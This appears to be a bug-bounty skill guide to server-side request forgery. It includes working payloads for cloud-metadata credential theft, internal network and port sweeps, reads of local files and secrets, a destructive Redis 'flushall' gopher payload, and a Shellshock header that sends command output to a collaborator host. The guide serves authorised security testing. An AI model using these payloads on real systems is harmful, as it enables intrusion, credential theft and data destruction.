---
name: bb-ssrf
description: "SSRF: cloud metadata theft, internal scanning, gopher smuggling, rebinding, OAST."
---

# SSRF — Bug Bounty Skill

## Overview

Server-Side Request Forgery is any case where the *server* makes a network request to a
destination the attacker influenced. The client sends a value; the backend dereferences it. The
attacker never needs the server to return the response — influencing where the request goes, and
sometimes merely *that* it goes, is already the vulnerability.

The important mental model: **do not ask "is this an SSRF?", ask "who actually makes this HTTP
request — my browser or the server?"** A parameter that only ever causes your own browser to fetch
something is a client-side bug. The same-looking parameter that the backend fetches is SSRF.

What makes it dangerous is not the request, it is the trust boundary it crosses. A server sits
behind the firewall, holds cloud credentials, and can reach things no external client can. Pointing
it at an internal address converts an external attacker into one inside the perimeter.

Where the surface hides:

- URL fetch parameters — `url=`, `uri=`, `src=`, `dest=`, `target=`, `image=`, `feed=`, `link=`.
- Feature-shaped surfaces, before you send a single request: "preview this link", "import from URL",
  "fetch a file", "webhook", "callback URL", "upload from URL", "render this page", "generate a PDF",
  "zip my files", "sync an avatar". Anywhere the product name implies the server will go get
  something, you have an SSRF candidate by shape alone.
- URL fields inside another protocol's payload — XML entities, SOAP bodies, SAML/OIDC metadata,
  GraphQL arguments, JSON blobs posted to an API.
- Document, feed and media processors — anything that parses remote content, especially PDF
  renderers, screenshot services and headless-browser workers.
- **Redirects and second-order flow.** A parameter that is not itself a URL may still end up as one
  after the server follows a `Location` header, resolves a shortener, or expands a template.
- **Non-HTTP fetches.** File-scheme, `gopher://`, `dict://`, `ftp://`, `file://` and `jar://` are
  SSRF too, and file-scheme is often the shortest path to local file read.

Impact ladder, cheapest to worst: blind request-triggering with no response data → internal port and
service discovery → response disclosure (full-read SSRF) → cloud metadata and temporary credentials
→ interaction with an unauthenticated internal control plane (Redis, Elasticsearch, Docker API,
Kubernetes, cloud IMDS) → RCE when the internal service can be driven to run code.

**The highest-value SSRF is usually not the SSRF.** Treat it as a pivot. The productive question
after proving a fetch is: *what does the application do with what it fetched?* If it validates,
signs, renders, stores, or forwards the fetched content, the SSRF is an entry to something else — a
JWKS substitution that lets you forge tokens, a file written into another tenant's storage, a local
file read that exposes credentials, a template rendered server-side. One chain of
`SSRF → local file read → hardcoded credentials → SQL injection → admin` is worth far more than the
fetch primitive that started it.

## Techniques & Methodology

### 1. Confirm the fetch is server-side before anything else

Point the parameter at a host you control and watch for the inbound request. Use a collaborator /
OOB listener rather than a public URL, because the request may come from an internal address and
never be visible from outside. If you get an interaction, you have SSRF; the absence of a *response*
does not mean the absence of a *request*.

Distinguish the three grades early, because they change the report and the payout:

- **Full-read** — the response body is returned to you (in the page, in an API field, inside a
  generated file, inside an error message).
- **Blind/partial** — you can only infer behaviour: timing, status codes, error differences, or an
  OOB callback.
- **Blind with no signal** — you get nothing but the callback. Still a finding if you can show the
  server made the request; much harder to escalate.

### 2. Enumerate every parameter that could be a URL

Do not stop at the obvious `url=`. Walk the application and note every input whose *name or
neighbourhood* implies a remote resource. Pay special attention to documentation, API schemas and
JS bundles: an endpoint that never appears in the UI may still accept a fetch URL.

The parameter vocabulary to grep a codebase or a proxy history for:

```
url=  uri=  path=  dest=  destination=  redirect=  src=  source=
link=  imageURL=  image_url=  avatar_url=  callback=  callback_url=
webhook=  feed=  import=  import_url=  target=  next=  continue=
```

Corresponding feature shapes to test with a collaborator URL, one request each:

```bash
# generic URL fetch
curl -X POST http://target.tld/api/fetch-url \
  -H "Content-Type: application/json" \
  -d '{"url": "http://COLLABORATOR.oastify.com"}'

# webhook registration
curl -X POST http://target.tld/api/webhooks \
  -H "Authorization: Bearer TOKEN" -H "Content-Type: application/json" \
  -d '{"callback_url": "http://COLLABORATOR.oastify.com/webhook"}'

# avatar / image-by-URL
curl -X POST http://target.tld/api/profile/avatar \
  -H "Authorization: Bearer TOKEN" -H "Content-Type: application/json" \
  -d '{"avatar_url": "http://COLLABORATOR.oastify.com/avatar.png"}'

# document import
curl -X POST http://target.tld/api/import \
  -H "Content-Type: application/json" \
  -d '{"import_url": "http://COLLABORATOR.oastify.com/data.csv"}'
```

Also remember the parameters that are not named like URLs: an analytics `Referer` that the server
fetches, a `User-Agent` echoed into a backend call, and any "check this link" validator.

### 3. Read the application's own JS and API response bodies

The parameter catalogue is frequently in the client bundle. Network config blobs (an axios/fetch
config dump carrying `baseURL`, an endpoint map, an OpenAPI document loaded by the frontend) list the
request machinery *and* the internal hosts. Reading the bundle is how you find fetch surfaces that
are not linked from any page.

### 4. Reach loopback and internal ranges

The payload set exists because parsers disagree about what an address *means*. Try, in order:

- Direct: `http://127.0.0.1/`, `http://localhost/`, `http://[::1]/`.
- Alternate encodings of 127.0.0.1 that a string filter will miss:
  `http://2130706433/` (decimal), `http://0x7f000001/` (hex), `http://0177.0.0.1/` (octal),
  `http://127.1/`, `http://127.0.0.1.nip.io/`.
- Private ranges: `10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`, and the CGNAT range
  `100.64.0.0/10` (frequently forgotten by blocklists).
- IPv4-mapped IPv6, which routinely slips past IPv4-only deny lists: `http://[::ffff:127.0.0.1]/`,
  `http://[0:0:0:0:0:ffff:7f00:1]/`.
- Link-local and metadata: `http://169.254.169.254/`, `http://[fd00:ec2::254]/`.
- Hostnames that resolve internally but look external, and DNS names you control that resolve to a
  private address.

### 5. Cloud metadata, including IMDSv2

The canonical high-value target. On AWS the classic path is
`http://169.254.169.254/latest/meta-data/` and, for credentials,
`/latest/meta-data/iam/security-credentials/<role>`, which yields an access key, secret key and
session token.

Where IMDSv2 is enforced, the instance requires a token and a plain GET returns `401`. If the SSRF
can set **headers** or **method**, request the token first:

```
PUT http://169.254.169.254/latest/api/token
X-aws-ec2-metadata-token-ttl-seconds: 21600
```

then replay with `X-aws-ec2-metadata-token: <token>`. A header-capable or method-capable SSRF turns
an IMDSv2 instance back into a credential leak. Where you cannot set headers, look for a
header-injection or CRLF primitive in the same parameter, or for a redirect you control that lands
on the metadata service.

Also worth probing on other platforms: GCP
(`http://metadata.google.internal/computeMetadata/v1/` with the `Metadata-Flavor: Google` header),
Azure (`/metadata/instance?api-version=...` with `Metadata: true`), DigitalOcean, Alibaba and
Oracle Cloud metadata endpoints.

### 6. Internal service discovery and protocol smuggling

Once loopback is reachable, sweep ports and identify services by response. Then switch schemes —
the protocol handlers are where blind SSRF becomes interactive:

- `gopher://` lets you speak raw TCP. This is how blind SSRF drives Redis, memcached and similar:
  craft the RESP/command bytes and send them via gopher. A typical Redis abuse posts a value into a
  key that something else writes out, or sets a cron/module payload.
- `dict://` reaches services on arbitrary ports and often reflects a little more than plain HTTP.
- `file://` reads the local filesystem directly — the shortest path from SSRF to LFI.
- `jar://`, `netdoc://` and `ftp://` are framework-specific but occasionally the only handler that
  is not filtered.

FastHTTP/gopher payloads are long and sensitive to exact bytes; build them in Burp, URL-encode once,
and keep the `_` -> `%5F` and CRLF escaping intact.

**Blind SSRF: measure the response time.** When nothing is reflected and no callback is possible, the
elapsed time is the oracle — a live host on a filtered port behaves differently from a dead one. Time
each request and compare:

```bash
# sweep an internal range; a live host shows a different elapsed time
for ip in 10.0.0.{1..10} 172.16.0.{1..10} 192.168.1.{1..10}; do
  start=$(date +%s%N)
  curl -X POST http://target.tld/api/fetch -d "{\"url\": \"http://$ip/\"}" -s -o /dev/null --max-time 5
  end=$(date +%s%N)
  echo "$ip: $(( (end - start) / 1000000 ))ms"
done
```

```bash
# port sweep on loopback, using curl's own timing
for port in 80 443 8080 8443 3000 5000 6379 27017 5432 3306 9200; do
  curl -X POST http://target.tld/api/fetch \
    -d "{\"url\": \"http://127.0.0.1:$port/\"}" -s -o /dev/null -w "%{time_total}\n"
  echo "port $port tested"
done
```

Ports worth including are the ones with a protocol you can drive afterwards: `6379` Redis, `27017`
MongoDB, `5432` Postgres, `3306` MySQL, `9200` Elasticsearch, `11211` memcached.

**A blind fetch plus an internal CGI is Shellshock.** When the SSRF reaches an internal server that
runs CGI, the vulnerability is downloadable from the internet if the fetcher passes your headers
through. Send the classic Shellshock vector in a header that reaches the internal CGI:

```http
Referer: http://192.168.0.§1§:8080
User-Agent: () { :; }; /usr/bin/nslookup $(whoami).COLLABORATOR.oastify.com
```

Sweep the subnet on the internal port and watch for the DNS callback, which confirms code execution
rather than mere reachability. This works precisely because the server-side fetch carries your headers
— a full-read SSRF that surfaces an internal CGI is an RCE, not just information disclosure.

**Chain the read into the service you found.** Redis reached by blind SSRF becomes a write primitive
(`gopher://`), memcached becomes deserialized-object injection, Elasticsearch becomes an index reader,
and an internal API reached with the server's own trust becomes authenticated access. The internal map
belongs in the report next to the fetch primitive:

| Host | Port | Service | Reachable |
|---|---|---|---|
| 10.0.0.5 | 6379 | Redis | yes |
| 10.0.0.10 | 9200 | Elasticsearch | yes |
| 169.254.169.254 | 80 | cloud metadata | yes |

### 7. Bypass allowlist and denylist filters

Filters are usually one of: a substring/denylist on the host, a regex on the whole URL, a resolve-
then-check race, or a check on the first redirect only. Corresponding bypasses:

- **Alternate encodings** of the blocked string: decimal/hex/octal IP forms, `%2f` and double
  encoding, uppercase percent codes, mixed-case schemes (`HtTp://`), a trailing dot
  (`localhost.`), and extra slashes.
- **Redirect chains.** Put an allowed URL first; that host returns a `302` to `169.254.169.254`.
  The validator sees the allowed host, the fetcher follows the redirect. This is the single most
  reliable filter bypass — always test it. Where you can only redirect once, chain two of your own
  hosts.
- **DNS rebinding / TOCTOU.** A hostname you control resolves to an allowed IP during validation and
  to `127.0.0.1` microseconds later when the request is actually made. Run your own authoritative
  DNS with a zero or near-zero TTL and alternate the answers.
- **Userinfo confusion.** `https://allowed.com@127.0.0.1/` parses the part before `@` as credentials;
  a naive `startswith`/`contains` check passes while the request goes to `127.0.0.1`.
- **Path confusion via the renderer.** When the fetch is performed by a browser or renderer rather
  than a plain HTTP client, path-normalisation tricks apply. A parameter that renders
  `/render/public/<input>` can be walked to an internal host with a traversal-plus-encoded-slash
  sequence, and because a real browser is used you can additionally POST a crafted form at the
  internal target.

### 8. Turn a fetch into local file read

When a parameter is documented as "fetch a remote file", point it at the local filesystem and it
becomes an inclusion primitive: `file:///etc/passwd`, `file:///proc/self/environ`,
`file:///proc/self/cmdline`, application config files, `.env`, and framework secret stores. Reading
`/proc/self/environ` and config files is how the chain to hardcoded credentials usually starts.

### 9. Use the response, not just the reachability

If the fetched content is echoed, stored, or handed back inside another artefact (a generated zip, a
PDF, a preview, a stored file in a bucket), you have a *read* primitive, not just a probe. Compare
the returned bytes against what the internal host actually serves — the difference between "I got a
200" and "here is the internal admin page" is the difference between a low and a critical.

**A server-side renderer is an SSRF sink with extra reach.** Where a PDF generator, screenshot service,
thumbnailer or SVG rasteriser fetches the URL, the renderer is a small browser running inside the
network: it follows redirects, resolves `file://` and loads external subresources, and often runs script.
The request engine is thus also a file-read and exfiltration engine. When you find a render feature,
treat it as a higher-capability SSRF target than a plain URL-fetch parameter — see
[server_side_rendering.md](server_side_rendering.md) for the renderer-specific capabilities and the
confinement controls that close them.

### 10. Consider the second-order consequence of every fetch

After confirming a fetch, ask each of these:

- Does the application **write** what it fetched somewhere I can reach, or into a namespace I should
  not own? If the write trusts a client-supplied path *and* runs with a privileged identity, the
  fetch becomes a cross-tenant write even when RLS would block a direct upload. The contradiction
  between "the server itself says I have no relationship to workspace A" and "my fetched content just
  landed in A's storage" *is* the vulnerability — and it needs no second account to prove.
- Does the application **trust** what it fetched — parse it, verify a signature against it, load
  config from it? Fetching a discovery document means controlling the JWKS URI, which means
  controlling the signing keys, which means minting your own tokens. The bug stops looking like SSRF
  and starts looking like authentication bypass.
- Does the application **render** it? A headless renderer plus SSRF is a route to the internal
  panels, and to stored content that other users will open.

## Payload / Script Library

Basic confirmation against loopback and metadata:

```bash
# plain internal reach
curl -s "https://target.tld/fetch?url=http://127.0.0.1:80/"
curl -s "https://target.tld/fetch?url=http://localhost:8080/admin"

# cloud metadata (AWS)
curl -s "https://target.tld/fetch?url=http://169.254.169.254/latest/meta-data/"
curl -s "https://target.tld/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/"
```

Loopback encodings that survive naive string filters:

```
http://127.0.0.1/
http://127.1/
http://2130706433/                  # decimal
http://0x7f000001/                  # hex
http://0177.0.0.1/                  # octal
http://127.0.0.1.nip.io/            # wildcard DNS to loopback
http://[::1]/
http://[::ffff:127.0.0.1]/          # IPv4-mapped IPv6
http://[0:0:0:0:0:ffff:7f00:1]/
http://100.64.0.1/                  # CGNAT, often missed by blocklists
```

URL-parser confusion beyond the userinfo form — the fragment and the authority are parsed differently
by validators and fetchers:

```
http://target.com@127.0.0.1/       # userinfo: host is 127.0.0.1
http://127.0.0.1#@target.com/      # fragment: some parsers stop at '#' before seeing '@target.com'
http://127.0.0.1%23@target.com/    # same, with the '#' encoded once
```

**DNS-rebinding services**, when you need a hostname that resolves to loopback or metadata without
controlling your own DNS. Use them where rebinding is the intended bypass, and note that many filters
denylist these well-known domains by name:

```
http://A.169.254.169.254.1time.<your-rebind-domain>/   # rebinder.net-style template
http://make-169-254-169-254-rr.1u.ms/                  # 1u.ms: encodes the target in the hostname
http://169.254.169.254.nip.io/                         # nip.io: wildcard DNS to the literal IP
```

The `1u.ms` and `nip.io` families are valuable because the *target address is written into the
hostname*, so the value looks like a domain to a regex filter while resolving to the IP you named.

IMDSv2 token flow, when headers or method control exist:

```http
PUT /latest/api/token HTTP/1.1
Host: 169.254.169.254
X-aws-ec2-metadata-token-ttl-seconds: 21600
```

```http
GET /latest/meta-data/iam/security-credentials/ HTTP/1.1
Host: 169.254.169.254
X-aws-ec2-metadata-token: <TOKEN_FROM_ABOVE>
```

Other clouds:

```bash
# GCP
curl "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token" \
     -H "Metadata-Flavor: Google"
# Azure
curl "http://169.254.169.254/metadata/instance?api-version=2021-02-01" -H "Metadata: true"
```

Local file read through the same primitive:

```
file:///etc/passwd
file:///proc/self/environ
file:///proc/self/cmdline
file:///app/.env
file:///var/www/html/config.php
```

Allowlist bypass shapes:

```
https://allowed.tld@127.0.0.1/
https://allowed.tld#@127.0.0.1/
https://127.0.0.1/allowed.tld
http://allowed.tld.127.0.0.1.nip.io/
https://allowed.tld/redirect?to=http://169.254.169.254/     # open redirect hop
http://127.0.0.1%2f@allowed.tld/
http://LOCALHOST/
http://[::ffff:7f00:1]/
```

**The whitelist double-encode.** When an allowlist accepts only one host but the fetcher decodes after
validating, encode the delimiter so the validator sees the allowed host and the fetcher sees the
internal one. The classic form encodes `#` twice — once so the outer URL survives transport, once so
the value that reaches the fetcher still has an unencoded `#`:

```
stockApi=http://localhost%2523@stock.weliketoshop.net/admin
```

Read that as: the app decodes `%2523` to `%23`, its check sees the allowed host
`stock.weliketoshop.net`, and the request that is finally issued resolves to `localhost` before the
fragment. `%2523` -> `%23` -> `#` is the whole trick; the number of decode layers is the variable to
probe.

**Sweep internal ranges rather than single hosts.** Once loopback is confirmed, an Intruder run over a
private subnet finds the real services — the admin panel is rarely on `.1`:

```http
stockApi=http://192.168.0.§1§:8080/admin
```

Set the payload position on the last octet and sweep `1-255`. Do the same on
`10.0.0.§1§`, `172.16.0.§1§` and the port position.

Gopher payload against Redis (double-encode the CRLFs for the outer URL):

```
gopher://127.0.0.1:6379/_%2A1%0D%0A%248%0D%0Aflushall%0D%0A
```

Enumerating candidate fetch parameters across a discovered URL set:

```bash
cat all_urls.txt | gf ssrf   | uro > ssrf_targets.txt
cat all_urls.txt | gf redirect | uro > redirect_targets.txt
```

`gf` extracts parameter-carrying URLs by pattern; `uro` de-duplicates the result. Run the same
pipeline with `ssrf`, `redirect` and `url` patterns and reconcile.

## Tools

- **Burp Collaborator / interactsh** — the out-of-band listener that proves a server-side request
  happened. Use it before any other SSRF tooling; it is the only way to see blind fetches.
- **SSRFmap** — given a request file and a parameter, automates module discovery (port scan, cloud
  metadata, Redis, MySQL, gopher) against a suspected SSRF.
- **Gopherus** — generates `gopher://` payloads for MySQL, FastCGI, Redis, SMTP and Zabbix, which
  saves building the byte sequences by hand.
- **interactsh / Burp Collaborator with a redirector** — combine with an open redirect on an allowed
  host to defeat allowlists.
- **Your own authoritative DNS** (e.g. a wildcard record with a very low TTL) — required for DNS
  rebinding/TOCTOU testing.
- **A local listener** (`nc -lvnp`, `python3 -m http.server`) — to characterise the fetcher: capture
  its User-Agent, headers, and whether it follows redirects, which tells you what the backend HTTP
  client is and therefore what it will accept.
- **`gf` + `uro`** — extract and de-duplicate SSRF-shaped parameters out of a large URL corpus.
- **A URL parser differential checklist** — test the same payload through Python `urllib`, Node
  `URL`, Go `net/url` and Java `URL` semantics, because the filter and the fetcher rarely use the
  same one.

## Testing Checklist

- [ ] Identify every parameter/feature that implies a server-side fetch (preview, import, webhook,
      callback, avatar, PDF, screenshot, RSS, "fetch from URL").
- [ ] Read the JS bundle and API schema for fetch surfaces not reachable from the UI.
- [ ] Confirm the fetch is server-side with an OOB listener before anything else.
- [ ] Determine the grade: full-read (response returned), blind (timing/status), or callback-only.
- [ ] Test loopback directly, then via decimal/hex/octal, `127.1`, `[::1]`, IPv4-mapped IPv6.
- [ ] Test private ranges including CGNAT `100.64.0.0/10`.
- [ ] Test cloud metadata; if `401`, attempt the IMDSv2 token flow with header/method control.
- [ ] Test non-HTTP schemes: `file://`, `gopher://`, `dict://`, `ftp://`, `jar://`.
- [ ] Port-scan loopback and internal ranges; fingerprint the services that answer.
- [ ] Drive an internal service through `gopher://` (Redis, FastCGI, memcached).
- [ ] Attempt the redirect-chain bypass with an allowed host as the first hop.
- [ ] Attempt DNS rebinding with your own low-TTL DNS.
- [ ] Attempt userinfo confusion (`allowed.tld@internal`).
- [ ] Test alternate encodings, casing, trailing dots and extra slashes against the filter.
- [ ] Check whether the fetched response is returned, stored, rendered, or written to another
      namespace — and escalate accordingly.
- [ ] Check whether the application trusts fetched content (signature/JWKS/config) and whether that
      leads to token forgery or config poisoning.
- [ ] Check whether the fetch is performed by a real browser/renderer and, if so, whether traversal
      in the render path reaches internal hosts.

## Notes & Edge Cases

- **A callback is the finding; a response is the severity.** Blind SSRF that only trips your
  listener is still reportable and still worth escalating, but do not describe it as if you read
  data. Many triagers close "SSRF" reports that are actually only "a request was made" without any
  demonstrated impact — so spend the effort on the second-order consequence before reporting.
- **The obvious internal target is often a duplicate.** Full internal SSRF to a metadata leak is
  frequently marked duplicate when it is reachable only through a panel that was the *original*
  reported bug. Establish whether your primitive is independently reachable, or whether it is a
  consequence of someone else's finding.
- **Metadata responses may be cached or trimmed.** If the response looks like an internal page but
  is missing the interesting parts, check whether an intermediary (the app's own cache, a rendering
  proxy) truncated it, and try the raw IP rather than a hostname to bypass a fronting proxy.
- **`localhost` is not the only name.** Services bind to `0.0.0.0`, to a container name, or to a
  Kubernetes service DNS name. Enumerate `.internal`, `*.svc.cluster.local` and container names as
  well as `127.0.0.1`.
- **A blocked scheme is not a blocked bug.** If `file://` and `gopher://` are refused, `http://` to a
  local service that you then drive with parameters still counts. Filtering is per-scheme far more
  often than it is per-destination.
- **Watch for the reverse false positive.** A parameter that only ever makes *your browser* fetch the
  URL is a client-side bug (open redirect, CSRF, self-XSS), not SSRF. Verify with an OOB listener
  from a clean session before claiming server-side.
- **Rebinding windows are small.** If the app validates and then fetches, the classic 0-TTL
  `A -> allowed IP` then `A -> 127.0.0.1` swap works; if it resolves and connects atomically you need
  a different primitive, so instrument both answers before concluding it is unexploitable.
- **When reached, prefer HTTPS-to-HTTP downgrade quirks and port 80 vs 443 mismatch.** Some fetchers
  validate the URL string and then connect on a different port than the one in the string, which is
  its own bypass.
- **Chained reads beat single reads.** Reading one internal page proves the bug; reading the
  credential file, then using that credential against an internal database, is what turns an SSRF
  report into a critical. Budget time for the chain, not just the proof.
